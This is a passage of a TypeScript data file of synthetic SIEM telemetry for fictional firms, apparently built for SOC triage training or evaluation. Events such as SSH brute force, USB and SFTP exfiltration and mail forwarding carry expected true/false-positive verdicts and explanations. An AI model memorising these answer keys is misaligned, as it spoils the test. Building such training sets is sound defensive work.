    raw: { "data.office365.Operation": "FileModified", "data.office365.SiteUrl": "/sites/Finance", "data.office365.ItemName": "Freight_Invoices_May.xlsx", "action_result": "allowed" }
  },
  {
    id: "gl_o365_104", ts: "2026-05-10T11:25:00.000Z",
    source: "o365", event_type: "sharepoint_access", severity: "informational",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "k.schmidt@globallogis.de", src_ip: "192.0.2.240",
    description: "k.schmidt saved Dispatch_Plan_KW19.xlsx on SharePoint /sites/Operations",
    raw: { "data.office365.Operation": "FileModified", "data.office365.SiteUrl": "/sites/Operations", "data.office365.ItemName": "Dispatch_Plan_KW19.xlsx", "action_result": "allowed" }
  },
  {
    id: "gl_o365_105", ts: "2026-05-10T14:10:00.000Z",
    source: "o365", event_type: "sharepoint_access", severity: "informational",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "p.braun@globallogis.de", src_ip: "192.0.2.240",
    description: "p.braun opened Shift_Roster_Week19.pdf on SharePoint /sites/Warehouse",
    raw: { "data.office365.Operation": "FileAccessed", "data.office365.SiteUrl": "/sites/Warehouse", "data.office365.ItemName": "Shift_Roster_Week19.pdf", "action_result": "allowed" }
  },
  // ── Sysmon (Windows endpoint telemetry) ───────────────────────────────────
  {
    id: "gl_sysmon_001", ts: "2026-05-10T08:35:00.000Z",
    source: "sysmon", event_type: "registry_set", severity: "informational",
    vendor: "Microsoft Sysmon", hostname: "WS-LOG-088", src_ip: "10.50.2.88",
    description: "Outlook profile registry updated for k.schmidt on WS-LOG-088",
    raw: { "winlog.event_id": "13", "winlog.channel": "Microsoft-Windows-Sysmon/Operational", "winlog.provider_name": "Microsoft-Windows-Sysmon", "winlog.event_data.EventType": "SetValue", "winlog.event_data.TargetObject": "HKU\\S-1-5-21-4021883764-1728540032-0-1131\\Software\\Microsoft\\Office\\16.0\\Outlook\\Profiles\\Main\\ServerName", "winlog.event_data.Image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "winlog.event_data.User": "GL\\k.schmidt", "action_result": "allowed" }
  },
  {
    id: "gl_sysmon_002", ts: "2026-05-10T10:30:00.000Z",
    source: "sysmon", event_type: "net_connection", severity: "informational",
    vendor: "Microsoft Sysmon", hostname: "WS-LOG-045", src_ip: "10.50.1.45",
    dst_ip: "10.50.5.10", dst_port: 1433,
    description: "MSSQL connection from WS-LOG-045 to SRV-GL-WMS01 - database query activity",
    network: { domain: "SRV-GL-WMS01" },
    raw: { "winlog.event_id": "3", "winlog.channel": "Microsoft-Windows-Sysmon/Operational", "winlog.provider_name": "Microsoft-Windows-Sysmon", "winlog.event_data.Image": "C:\\Program Files\\GL\\WmsClient\\WmsClient.exe", "winlog.event_data.Protocol": "tcp", "winlog.event_data.SourceIp": "10.50.1.45", "winlog.event_data.DestinationIp": "10.50.5.10", "winlog.event_data.DestinationPort": "1433", "winlog.event_data.DestinationHostname": "SRV-GL-WMS01", "action_result": "allowed" }
  },
  // ── Sophos - additional events ────────────────────────────────────────────
  {
    id: "gl_sx_004", ts: "2026-05-10T07:10:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "Sophos Intercept X", hostname: "WH-TERM-005", src_ip: "10.50.10.5",
    description: "Barcode scanner process started on WH-TERM-005",
    process: { name: "BarcodePro.exe", pid: 1250, parent_name: "explorer.exe", parent_pid: 1100, user: "SYSTEM" },
    raw: { "sophos.event_type": "Process", "sophos.detection_name": "none", "action_result": "allowed" }
  },
  {
    id: "gl_sx_005", ts: "2026-05-10T09:15:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "Sophos Intercept X", hostname: "SRV-GL-ERP01", src_ip: "10.50.5.20",
    description: "SAP RFC listener (rfcexec.exe) started on SRV-GL-ERP01",
    process: { name: "rfcexec.exe", pid: 2800, parent_name: "sapstartsrv.exe", parent_pid: 2600, user: "svc-sap" },
    raw: { "sophos.event_type": "Process", "sophos.detection_name": "none", "action_result": "allowed" }
  },
  {
    id: "gl_sx_006", ts: "2026-05-10T14:30:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "Sophos Intercept X", hostname: "SRV-GL-WMS01", src_ip: "10.50.5.10",
    description: "WMS scheduled backup on SRV-GL-WMS01",
    process: { name: "robocopy.exe", pid: 6100, parent_name: "svchost.exe", parent_pid: 5900, user: "svc-backup", cmdline: "robocopy E:\\WMS\\data \\\\NAS-GL-01\\wms-backup /MIR /LOG:backup.log" },
    raw: { "sophos.event_type": "Process", "sophos.detection_name": "none", "action_result": "allowed" }
  },
  // ── Active Directory - additional events ──────────────────────────────────
  {
    id: "gl_ad_005", ts: "2026-05-10T05:55:00.000Z",
    source: "ad", event_type: "auth_success", severity: "informational",
    vendor: "Windows Security", user_email: "wh-shift-a@globallogis.de", src_ip: "10.50.10.0",
    hostname: "WH-TERM-001",
    description: "Shared shift account wh-shift-a signed in interactively on WH-TERM-001 at shift start",
    raw: { "winlog.event_id": "4624", "winlog.event_data.TargetLogonId": "0x54C373", "winlog.event_data.LogonType": "2", "winlog.event_data.TargetUserName": "wh-shift-a", "winlog.event_data.TargetDomainName": "GLOBALLOGIS", "winlog.event_data.AuthenticationPackageName": "Kerberos", "winlog.event_data.WorkstationName": "WH-TERM-001", "action_result": "allowed" }
  },
  {
    id: "gl_ad_006", ts: "2026-05-10T06:30:00.000Z",
    source: "ad", event_type: "auth_success", severity: "informational",
    vendor: "Windows Security", user_email: "svc-erp@globallogis.de", src_ip: "10.50.5.20",
    hostname: "DC-GL-FRA01",
    description: "svc-erp requested a Kerberos service ticket for svc-sap (SAP on SRV-GL-ERP01)",
    raw: { "winlog.event_id": "4769", "winlog.event_data.ServiceName": "svc-sap", "winlog.event_data.TicketEncryptionType": "0x12", "action_result": "allowed" }
  },
  {
    id: "gl_ad_007", ts: "2026-05-10T08:45:00.000Z",
    source: "ad", event_type: "account_modify", severity: "low",
    vendor: "Windows Security", user_email: "a.weber@globallogis.de", src_ip: "10.50.1.5", hostname: "DC-GL-FRA01",
    description: "a.weber applied GPO GL-Warehouse-Lockdown to WH-OU",
    raw: { "winlog.event_id": "5136", "winlog.event_data.ObjectClass": "groupPolicyContainer", "winlog.event_data.ObjectDN": "GL-Warehouse-Lockdown", "action_result": "allowed" }
  },
  // ── Cisco ASA / Firepower - additional events ─────────────────────────────
  {
    id: "gl_fw_003", ts: "2026-05-10T07:35:00.000Z",
    source: "vpn", event_type: "vpn_login", severity: "informational",
    vendor: "Cisco AnyConnect", user_email: "truck.driver.012@globallogis.de", src_ip: "198.51.100.193",
    description: "Truck GPS device VPN connected from road (DE)",
    raw: { "cisco.asa.tunnel_group": "IoT-GPS-Devices", "cisco.asa.client_os": "Linux Embedded", "cisco.asa.group_policy": "split-tunnel", "action_result": "allowed" }
  },
  {
    id: "gl_fw_004", ts: "2026-05-10T11:20:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "informational",
    vendor: "Cisco Firepower", src_ip: "10.50.5.20", dst_ip: "52.28.41.8", dst_port: 8443,
    protocol: "tcp",
    description: "Outbound HTTPS connection from SRV-GL-ERP01 to SAP S/4HANA cloud connector - allowed",
    raw: { "cisco.ftd.action": "Allow", "cisco.ftd.rule_name": "ERP-outbound", "cisco.ftd.application_protocol": "sap-cloud", "action_result": "allowed" }
  },
  {
    id: "gl_fw_005", ts: "2026-05-10T15:00:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "medium",
    vendor: "Cisco Firepower", src_ip: "198.51.100.194", dst_ip: "192.0.2.240", dst_port: 23,
    protocol: "tcp",
    description: "Inbound Telnet scan from 198.51.100.194 to 192.0.2.240 - blocked, legacy protocol probe",
    raw: { "cisco.ftd.action": "Block", "cisco.ftd.security_intelligence_category": "Attackers", "action_result": "blocked", "source.geo.country_name": "China" }
  },
  // ── Sysmon - additional events ────────────────────────────────────────────
  {
    id: "gl_sysmon_003", ts: "2026-05-10T09:50:00.000Z",
    source: "sysmon", event_type: "file_modify", severity: "informational",
    vendor: "Microsoft Sysmon", hostname: "SRV-GL-ERP01", src_ip: "10.50.5.20",
    description: "svc-erp accessed PLC config file on SRV-GL-ERP01",
    file: { path: "E:\\OT\\configs\\plc_line3.cfg" },
    raw: { "winlog.event_id": "11", "winlog.channel": "Microsoft-Windows-Sysmon/Operational", "winlog.provider_name": "Microsoft-Windows-Sysmon", "winlog.event_data.TargetFilename": "E:\\OT\\configs\\plc_line3.cfg", "winlog.event_data.Image": "E:\\SAP\\bin\\svc-erp.exe", "winlog.event_data.User": "GL\\svc-erp", "action_result": "allowed" }
  },
  {
    id: "gl_sysmon_004", ts: "2026-05-10T13:15:00.000Z",
    source: "sysmon", event_type: "driver_load", severity: "low",
    vendor: "Microsoft Sysmon", hostname: "WH-TERM-012", src_ip: "10.50.10.12",
    description: "USBSTOR.SYS removable-media driver loaded on WH-TERM-012",
    raw: { "winlog.event_id": "6", "winlog.channel": "Microsoft-Windows-Sysmon/Operational", "winlog.provider_name": "Microsoft-Windows-Sysmon", "winlog.event_data.ImageLoaded": "C:\\Windows\\System32\\drivers\\USBSTOR.SYS", "winlog.event_data.Signed": "true", "winlog.event_data.Signature": "Microsoft Windows", "action_result": "allowed" }
  },
  {
    id: "gl_sysmon_005", ts: "2026-05-10T16:00:00.000Z",
    source: "sysmon", event_type: "process_create", severity: "low",
    vendor: "Microsoft Sysmon", hostname: "SRV-GL-WMS01", src_ip: "10.50.5.10",
    description: "New scheduled task created on SRV-GL-WMS01",
    process: { name: "schtasks.exe", pid: 7200, parent_name: "cmd.exe", parent_pid: 7100, user: "svc-wms", cmdline: "schtasks /create /tn WMS-Nightly-Report /tr \"C:\\WMS\\bin\\report.bat\" /sc DAILY /st 02:00" },
    raw: { "winlog.event_id": "1", "winlog.channel": "Microsoft-Windows-Sysmon/Operational", "winlog.provider_name": "Microsoft-Windows-Sysmon", "winlog.event_data.Image": "C:\\Windows\\System32\\schtasks.exe", "winlog.event_data.ParentImage": "C:\\Windows\\System32\\cmd.exe", "winlog.event_data.User": "GL\\svc-wms", "winlog.event_data.IntegrityLevel": "High", "action_result": "allowed" }
  },
  // ── False Positive Training Events ────────────────────────────────────────
  {
    id: "gl_fp_001", ts: "2026-05-10T06:30:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "medium",
    vendor: "Cisco Firepower", src_ip: "10.50.5.10", dst_ip: "198.51.100.195", dst_port: 21,
    protocol: "tcp", expected_verdict: "fp",
    fp_explanation: "SRV-GL-WMS01 connects to a logistics partner (DHL DE) via FTP several times a day to exchange shipping manifests. The FTP session is to a whitelisted partner IP (DHL's EDI gateway) and was added to the firewall allowlist under change CHG-GL-120. The large upload is shipment data - expected for a logistics operator.",
    description: "FTP connection from SRV-GL-WMS01 to DHL EDI gateway - scheduled shipping manifest transfer",
    raw: { "cisco.ftd.action": "Allow", "cisco.ftd.rule_name": "WMS-FTP-Partner", "cisco.ftd.application_protocol": "ftp", "cisco.ftd.initiator_bytes": "52428800", "action_result": "allowed" }
  },
  {
    id: "gl_fp_002", ts: "2026-05-10T10:00:00.000Z",
    source: "edr", event_type: "process_create", severity: "medium",
    vendor: "Sophos Intercept X", hostname: "SRV-GL-ERP01", src_ip: "10.50.5.20",
    expected_verdict: "fp",
    fp_explanation: "SAP admin used wmic.exe to query system info on the ERP server during a capacity review. SAP BASIS administrators regularly use wmic for performance monitoring on Windows Server. The query (wmic computersystem get TotalPhysicalMemory) is read-only and poses no risk. Source process: sap-basis-admin account on the ERP server.",
    description: "wmic.exe SAP capacity check on SRV-GL-ERP01 (BASIS admin)",
    process: { name: "wmic.exe", pid: 3300, parent_name: "cmd.exe", parent_pid: 3200, user: "sap-basis-admin", cmdline: "wmic computersystem get TotalPhysicalMemory,NumberOfLogicalProcessors /format:csv" },
    raw: { "sophos.event_type": "Process", "sophos.detection_name": "none", "action_result": "allowed" }
  },
  {
    id: "gl_fp_003", ts: "2026-05-10T22:00:00.000Z",
    source: "ad", event_type: "auth_success", severity: "medium",
    vendor: "Windows Security", user_email: "dc-replication@globallogis.de",
    src_ip: "10.50.100.5", hostname: "DC-GL-FRA01", expected_verdict: "fp",
    fp_explanation: "This is the scheduled inter-site AD replication between GlobalLogis domain controllers in Frankfurt and Warsaw (the default site-link interval is 180 minutes, so it recurs through the day). The logon is an automated DC replication account (Event ID 4624, logon type 3) - not a human login. Replication traffic between DCs is expected and should not be flagged as suspicious.",
    description: "Active Directory replication logon from DC-GL-FRA01 to DC-GL-WAW01 - scheduled inter-site sync",
    raw: { "winlog.event_id": "4624", "winlog.event_data.LogonType": "3", "winlog.event_data.ProcessName": "lsass.exe", "winlog.event_data.AuthenticationPackageName": "Kerberos", "action_result": "allowed" }
  },

  // ── IT Verify events - GlobalLogis ──────────────────────────────────────────
  {
    id: "gl_itv_001", ts: "2026-05-10T09:30:00.000Z",
    source: "ad", event_type: "account_modify", severity: "medium",
    vendor: "Windows Security", hostname: "DC-GL-FRA01",
    user_email: "it.admin.gl@globallogis.de",
    description: "it.admin.gl reset password for warehouse supervisor k.bauer",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: Helpdesk ticket INC-GL-7712 from k.bauer (Warehouse Supervisor, FRA). k.bauer forgot their password after returning from sick leave. Identity verified via employee ID and manager callback. Password reset performed by Tier-1 support within SLA.",
    raw: {
      "winlog.event_id": "4724", "winlog.event_data.TargetUserName": "k.bauer", "winlog.event_data.TargetDomainName": "GL",
      "winlog.event_data.SubjectUserName": "it.admin.gl", "winlog.event_data.SubjectDomainName": "GL", "host.name": "DC-GL-FRA01",
      "action_result": "success"
    }
  },
  {
    id: "gl_itv_002", ts: "2026-05-10T12:50:00.000Z",
    source: "ad", event_type: "privilege_escalation", severity: "high",
    vendor: "Windows Security", hostname: "SRV-GL-ERP01",
    user_email: "svc-erp@globallogis.de",
    description: "svc-erp granted local admin rights on SRV-GL-ERP01",
    expected_verdict: "fp", is_detection: true,
    fp_explanation: "A service account added to a server's local Administrators group is a privilege change that should always be verified. IT confirms change CHG-GL-2026-0331: the SAP kernel upgrade on SRV-GL-ERP01 needs svc-erp in local Administrators during today's maintenance window, it.admin.gl made the change, and removal is scheduled after the upgrade. An approved, time-boxed change by the named administrator is benign; the same 4732 with no ticket would be escalated.",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: change CHG-GL-2026-0331, approved by the change advisory board, adds svc-erp to the local Administrators group on SRV-GL-ERP01 for the SAP kernel upgrade in today's maintenance window, which is open now. it.admin.gl made the change and removes it when the upgrade is signed off.",
    // The full Security-log record (4732: TargetUserName is the group, the account added is MemberName /
    // MemberSid), the shape every other group change in the feed has.
    raw: winGroupMemberAdd({
      companyId: "globallogis", id: "gl_itv_002", ts: "2026-05-10T12:50:00.000Z", host: "SRV-GL-ERP01", targetUser: "it.admin.gl",
      userEmail: "it.admin.gl@globallogis.de", eventId: "4732", subjectUser: "it.admin.gl", subjectSid: domainSidFor("globallogis", "it.admin.gl"),
      memberName: "CN=svc-erp,OU=Service Accounts,DC=globallogis,DC=de", memberSid: domainSidFor("globallogis", "svc-erp"),
      groupName: "Administrators", groupDomain: "Builtin", groupSid: "S-1-5-32-544", recordId: "5520918",
    }).raw,
  },
  {
    id: "gl_itv_003", ts: "2026-05-10T17:10:00.000Z",
    source: "ad", event_type: "account_create", severity: "medium",
    vendor: "Windows Security", hostname: "DC-GL-FRA01",
    user_email: "it.admin.gl@globallogis.de",
    description: "it.admin.gl created new svc-logistics2 service account",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: Change CHG-GL-558 from the Infrastructure team. New service account required for the WMS 3.2 upgrade scheduled for later this week. Account creation pre-approved by IT Manager and documented in the software deployment plan.",
    raw: {
      "winlog.event_id": "4720", "winlog.event_data.TargetUserName": "GL\\svc-logistics2",
      "winlog.event_data.SubjectUserName": "GL\\it.admin.gl", "host.name": "DC-GL-FRA01",
      "action_result": "success"
    }
  },

  // ── Normal auth-failure noise - GlobalLogis ──────────────────────────────────
  {
    id: "gl_fail_01", ts: "2026-05-10T06:45:00.000Z",
    source: "ad", event_type: "auth_failure", severity: "low",
    vendor: "Windows Security", hostname: "WH-TERM-012",
    user_email: "p.braun@globallogis.de", src_ip: "10.50.10.12",
    description: "p.braun failed warehouse terminal login (forgot PIN)",
    raw: { "winlog.event_id": "4625", "winlog.event_data.LogonType": "2", "winlog.event_data.SubStatus": "0xC000006A",
           "winlog.event_data.FailureReason": "Bad PIN at warehouse terminal",
           "user.name": "GL\\p.braun", "host.name": "WH-TERM-012", "action_result": "deny" }
  },
  {
    id: "gl_fail_02", ts: "2026-05-10T08:30:00.000Z",
    source: "ad", event_type: "auth_failure", severity: "low",
    vendor: "Windows Security", hostname: "SRV-GL-ERP01",
    user_email: "svc-erp@globallogis.de", src_ip: "10.50.5.20",
    description: "svc-erp failed SAP authentication (service restart pending)",
    raw: { "winlog.event_id": "4625", "winlog.event_data.LogonType": "5", "winlog.event_data.SubStatus": "0xC000006A",
           "winlog.event_data.FailureReason": "Service account NTLM failure - SAP restart needed",
           "user.name": "GL\\svc-erp", "host.name": "SRV-GL-ERP01", "action_result": "deny" }
  },
  {
    id: "gl_fail_03", ts: "2026-05-10T14:50:00.000Z",
    source: "ad", event_type: "auth_failure", severity: "low",
    vendor: "Windows Security", hostname: "WS-LOG-088",
    user_email: "k.bauer@globallogis.de", src_ip: "10.50.2.88",
    user_title: "Logistics Coordinator",
    description: "k.bauer failed RDP login on SRV-GL-ERP01 - password expired, 90-day rotation policy",
    raw: { "winlog.event_id": "4625", "winlog.event_data.LogonType": "10", "winlog.event_data.SubStatus": "0xC0000071",
           "winlog.event_data.FailureReason": "Password expired", "user.name": "GL\\k.bauer",
           "host.name": "WS-LOG-088", "action_result": "deny" }
  },

  // ── Brute-force attack events - GlobalLogis ──────────────────────────────────
  {
    id: "gl_bf_01", ts: "2026-05-10T09:10:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "high",
    vendor: "Cisco Firepower", hostname: "SRV-GL-LINUX01", src_ip: "198.51.100.97",
    mitre_technique: "T1110.001", mitre_tactic: "Credential Access",
    expected_verdict: "tp", is_detection: true,
    description: "38 short-lived inbound SSH connections from 198.51.100.97 to SRV-GL-LINUX01 within 2 minutes",
    raw: { "cisco.ftd.action": "Allow", "cisco.ftd.application_protocol": "SSH",
           "cisco.ftd.rule_name": "OUTSIDE-IN-MGMT",
           "cisco.ftd.initiator_bytes": "3040", "cisco.ftd.responder_bytes": "5120",
           "cisco.ftd.connection_duration": "1",
           "source.ip": "198.51.100.97", "source.geo.country_name": "Ukraine",
           "destination.ip": "10.50.9.31", "destination.port": "22",
           "action_result": "allowed" }
  },
  {
    id: "gl_bf_02", ts: "2026-05-10T09:13:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "high",
    vendor: "Cisco Firepower", hostname: "SRV-GL-APP02", src_ip: "198.51.100.97",
    mitre_technique: "T1110.001", mitre_tactic: "Credential Access",
    expected_verdict: "tp", is_detection: true,
    description: "The same source IP opened 36 further SSH connections, now to SRV-GL-APP02",
    raw: { "cisco.ftd.action": "Allow", "cisco.ftd.application_protocol": "SSH",
           "cisco.ftd.rule_name": "OUTSIDE-IN-MGMT",
           "cisco.ftd.initiator_bytes": "2880", "cisco.ftd.responder_bytes": "4864",
           "cisco.ftd.connection_duration": "1",
           "source.ip": "198.51.100.97",
           "source.geo.country_name": "Ukraine", "destination.ip": "10.50.6.45",
           "destination.port": "22", "action_result": "allowed" }
  },
  {
    id: "gl_bf_03", ts: "2026-05-10T09:15:00.000Z",
    source: "linux_audit", event_type: "linux_execve", severity: "high",
    vendor: "Linux auditd", hostname: "SRV-GL-LINUX01", src_ip: "198.51.100.97",
    mitre_technique: "T1110.001", mitre_tactic: "Credential Access",
    expected_verdict: "tp", is_detection: true,
    description: "fail2ban banned 198.51.100.97 in the sshd jail on SRV-GL-LINUX01 for 600 seconds",
    process: { name: "fail2ban-client", pid: 1201, parent_name: "fail2ban-server", parent_pid: 1180,
               cmdline: "fail2ban-client set sshd banip 198.51.100.97" },
    raw: { "auditd.log.record_type": "EXECVE", "auditd.log.pid": "1201",
           "process.executable": "/usr/bin/fail2ban-client",
           "process.args": "set sshd banip 198.51.100.97",
           "fail2ban.jail": "sshd", "fail2ban.action": "ban",
           "fail2ban.ban_ip": "198.51.100.97", "fail2ban.ban_time": "600",
           "source.ip": "198.51.100.97", "action_result": "blocked" }
  },
  {
    id: "gl_bf_04", ts: "2026-05-10T09:17:00.000Z",
    source: "firewall", event_type: "net_blocked", severity: "high",
    vendor: "Cisco Firepower", src_ip: "198.51.100.97", dst_port: 22,
    mitre_technique: "T1110.001", mitre_tactic: "Credential Access",
    expected_verdict: "tp", is_detection: true,
    description: "Cisco Firepower blocked inbound SSH from 198.51.100.97 at the perimeter access-control rule",
    raw: { "cisco.ftd.action": "Block", "cisco.ftd.access_control_rule_name": "OUTSIDE-IN-SSH-BLOCK",
           "cisco.ftd.application_protocol": "SSH",
           "cisco.ftd.ingress_interface": "outside", "cisco.ftd.egress_interface": "inside",
           "network.transport": "tcp",
           "source.ip": "198.51.100.97", "source.geo.country_name": "Ukraine",
           "destination.port": "22",
           "action_result": "blocked" }
  },

  // ── Bulk data copy - GlobalLogis ─────────────────────────────────────────────
  {
    id: "gl_copy_01", ts: "2026-05-10T01:30:00.000Z",
    source: "sysmon", event_type: "process_create", severity: "informational",
    vendor: "Microsoft Sysmon", hostname: "SRV-GL-SAP01", user_email: "svc-backup@globallogis.de",
    src_ip: "10.20.1.30",
    description: "svc-backup copied 31 GB of SAP data to NAS-GL-ARCHIVE - scheduled incremental backup job",
    process: { name: "robocopy.exe", pid: 5900, parent_name: "svchost.exe", parent_pid: 5800,
               user: "GL\\svc-backup", cmdline: "robocopy E:\\SAP\\export \\\\NAS-GL-ARCHIVE\\sap-nightly /MIR /LOG:sap-backup.log" },
    raw: {
      "winlog.event_id": "1", "process.name": "robocopy.exe",
      "action_result": "allowed" }
  },
  {
    id: "gl_copy_fp_01", ts: "2026-05-10T10:05:00.000Z",
    source: "sysmon", event_type: "process_create", severity: "low",
    // Was p.brandt on WS-GL-ACC-07, the finance seat a story victim lands on: in that shift the decoy export read as
    // the incident. t.braun (Finance) runs the audit export from their own desk.
    vendor: "Microsoft Sysmon", hostname: "WS-GL-ACC-04", user_email: "t.braun@globallogis.de",
    user_title: "Finance",
    src_ip: "10.20.2.104",
    description: "t.braun exported 41,000 SAP logistics records on WS-GL-ACC-04 for the external audit",
    expected_verdict: "fp",
    fp_explanation: "CFO and DPO approved this export for the annual EY audit. Reference GL-AUDIT-2026-03. Data stays within the audit firm's secure portal.",
    process: { name: "sapgui.exe", pid: 6610, parent_name: "explorer.exe", parent_pid: 5900,
               user: "GL\\t.braun", cmdline: "sapgui /NWBC /B SE16 export=GL_CUSTOMERS_2025" },
    raw: {
      "winlog.event_id": "1",
      "action_result": "allowed" }
  },
  {
    id: "gl_copy_atk_01", ts: "2026-05-10T18:52:00.000Z",
    source: "sysmon", event_type: "file_create", severity: "high",
    vendor: "Microsoft Sysmon", hostname: "SRV-GL-WMS01", user_email: "k.bauer@globallogis.de",
    user_title: "Logistics Coordinator",
    src_ip: "10.50.5.10",
    mitre_technique: "T1052.001", mitre_tactic: "Exfiltration",
    expected_verdict: "tp", is_detection: true,
    description: "k.bauer copied 14 GB of WMS shipment records to a USB drive on SRV-GL-WMS01 at 18:52",
    raw: {
      "winlog.event_id": "11",
      "winlog.event_data.Image": "C:\\Windows\\explorer.exe",
      "winlog.event_data.TargetFilename": "E:\\WMS_EXPORT_MAY2026.zip",
      "user.name": "GL\\k.bauer", "host.name": "SRV-GL-WMS01",
      "action_result": "allowed" }
  },
  {
    id: "gl_copy_atk_02", ts: "2026-05-10T21:18:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "high",
    vendor: "Cisco Firepower", hostname: "SRV-GL-APP02", src_ip: "10.50.6.45", user_email: "j.gruber@globallogis.de",
    mitre_technique: "T1048", mitre_tactic: "Exfiltration",
    expected_verdict: "tp", is_detection: true,
    description: "SRV-GL-APP02 sent 2.1 GB of customer data over SFTP to an external IP after hours",
    raw: {
      "cisco.ftd.action": "Allow", "cisco.ftd.application_protocol": "sftp",
      "source.ip": "10.50.6.45", "destination.ip": "93.184.216.119",
      "destination.port": "22", "cisco.ftd.initiator_bytes": "2254857216",
      "cisco.ftd.connection_duration": "820",
      "cisco.ftd.rule_name": "default-outbound",
      "action_result": "allowed" }
  },

  // ── Email forwarding - GlobalLogis (O365 / Exchange) ─────────────────────────
  {
    id: "gl_fwd_01", ts: "2026-05-10T08:12:00.000Z",
    source: "o365", event_type: "account_modify", severity: "informational",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "m.wagner@globallogis.de", src_ip: "10.20.2.55",
    user_title: "Logistics Coordinator",
    description: "m.wagner created an Exchange rule forwarding dispatch alerts to the dispatch-desk@globallogis.de shared mailbox - IT confirmed",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirms request INC-GL-7740: m.wagner asked to forward dispatch alerts to the dispatch-desk shared mailbox so the desk sees them while m.wagner is out on the warehouse floor, approved by the logistics manager.",
    raw: {
      "data.office365.Operation": "New-InboxRule", "data.office365.UserId": "m.wagner@globallogis.de",
      "data.office365.Parameters": "ForwardTo=dispatch-desk@globallogis.de; SubjectContainsWords=dispatch,urgent,delivery",
      "data.office365.ClientIP": "10.20.2.55", "action_result": "allowed" }
  },
  {
    id: "gl_fwd_fp_01", ts: "2026-05-10T07:38:00.000Z",
    source: "o365", event_type: "account_modify", severity: "low",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "l.kowalski@globallogis.de", src_ip: "10.20.2.77",
    user_title: "SAP Admin",
    description: "l.kowalski set their mailbox to forward to the sap-basis-team@globallogis.de shared mailbox for sabbatical cover",
    expected_verdict: "fp",
    fp_explanation: "A mailbox forward is worth a look, because forwarding is how a mailbox takeover quietly collects mail. The record answers it: the destination is sap-basis-team@globallogis.de, GlobalLogis's own SAP team mailbox, a copy stays in l.kowalski's mailbox, the change came from the office network, and HR ticket GL-HR-2026-055 covers l.kowalski's sabbatical. An internal, ticketed cover forward is benign. A forward to a personal or outside address would not be closed this way: company mail leaving the tenant is a policy violation for compliance even with a manager's approval.",
    raw: {
      "data.office365.Operation": "Set-Mailbox", "data.office365.UserId": "l.kowalski@globallogis.de",
      "data.office365.Parameters": "ForwardingSmtpAddress=smtp:sap-basis-team@globallogis.de; DeliverToMailboxAndForward=true",
      "data.office365.ClientIP": "10.20.2.77",
      "action_result": "allowed" }
  },
  {
    id: "gl_fwd_atk_01", ts: "2026-05-10T23:04:00.000Z",
    source: "o365", event_type: "account_modify", severity: "high",
    vendor: "Microsoft 365 Unified Audit Log", user_email: "sec-canary.ops@globallogis.de", src_ip: "198.51.100.196",
    user_title: "Security canary mailbox",
    mitre_technique: "T1114.003", mitre_tactic: "Collection",
    expected_verdict: "fp", is_detection: true,
    description: "An inbox rule on the sec-canary.ops mailbox forwards keyword-matched mail to an external protonmail.com address",
    fp_explanation: "A keyword forward to an external address from a foreign IP looks exactly like BEC collection, which is why the alert fires. The mailbox is sec-canary.ops, a security-owned canary account with synthetic mail, and IT confirms ticket SEC-GL-077: h.schneider's scheduled test of the forwarding detection, run through the test vendor's address in Bucharest. Close it against the ticket; the same rule on a real employee mailbox would be an incident.",
    it_verify_result: "confirmed",
    it_verify_message: "IT confirmed: ticket SEC-GL-077 is the scheduled test of the mail-forwarding detection, run by h.schneider (IT Engineer) on the canary mailbox sec-canary.ops. The forwarding target gl-canary-sink@protonmail.com and the source 198.51.100.196 are the test vendor's, as listed in the test plan.",
    raw: {
      "data.office365.Operation": "New-InboxRule", "data.office365.UserId": "sec-canary.ops@globallogis.de",
      "data.office365.Parameters": "ForwardTo=gl-canary-sink@protonmail.com; SubjectContainsWords=contract,customer,supplier",
      "data.office365.ClientIP": "198.51.100.196",
      "GeoLocation.country_name": "Romania", "GeoLocation.city_name": "Bucharest",
      "data.office365.ResultStatus": "Succeeded",
      "data.office365.Workload": "Exchange",
      "action_result": "allowed" }
  },
];

// ─────────────────────────────────────────────────────────────────────────────
// Company 5 - QuantumBank Corp.
// CrowdStrike Falcon Elite + AWS (Zurich, eu-central-2) + Okta + CyberArk PAM + Zscaler
// Banking/Finance: strictest controls, PCI-DSS, MFA everywhere
// ─────────────────────────────────────────────────────────────────────────────

const QUANTUMBANK_EVENTS: TelemetryEvent[] = [
  // ── Okta (Zero Trust SSO) ─────────────────────────────────────────────────
  {
    id: "qb_okta_001", ts: "2026-05-10T08:00:00.000Z",
    source: "okta", event_type: "auth_success", severity: "informational",
    vendor: "Okta", user_email: "f.zimmermann@quantumbank.ch", src_ip: "10.100.1.55",
    user_title: "Equity Trader",
    hostname: "WKS-QB-055",
    description: "f.zimmermann signed in to Okta (FIDO2) on WKS-QB-055",
    raw: { "okta.eventType": "user.session.start", "okta.authenticationContext.credentialType": "PASSWORD", "okta.debugContext.debugData.factor": "WEBAUTHN", "okta.debugContext.debugData.riskLevel": "LOW", "okta.device.managed": "true", "action_result": "allowed" }
  },
  {
    id: "qb_okta_002", ts: "2026-05-10T08:30:00.000Z",
    source: "okta", event_type: "auth_success", severity: "informational",
    vendor: "Okta", user_email: "e.steiner@quantumbank.ch", src_ip: "10.100.1.33",
    user_title: "Risk Analyst",
    description: "e.steiner signed in to CoreBanking-System via Okta",
    raw: { "okta.eventType": "app.oauth2.as.token.grant", "okta.target.displayName": "CoreBanking-System", "okta.debugContext.debugData.riskLevel": "LOW", "action_result": "allowed" }
  },
  {
    id: "qb_okta_003", ts: "2026-05-10T09:15:00.000Z",
    source: "okta", event_type: "mfa_challenge", severity: "low",
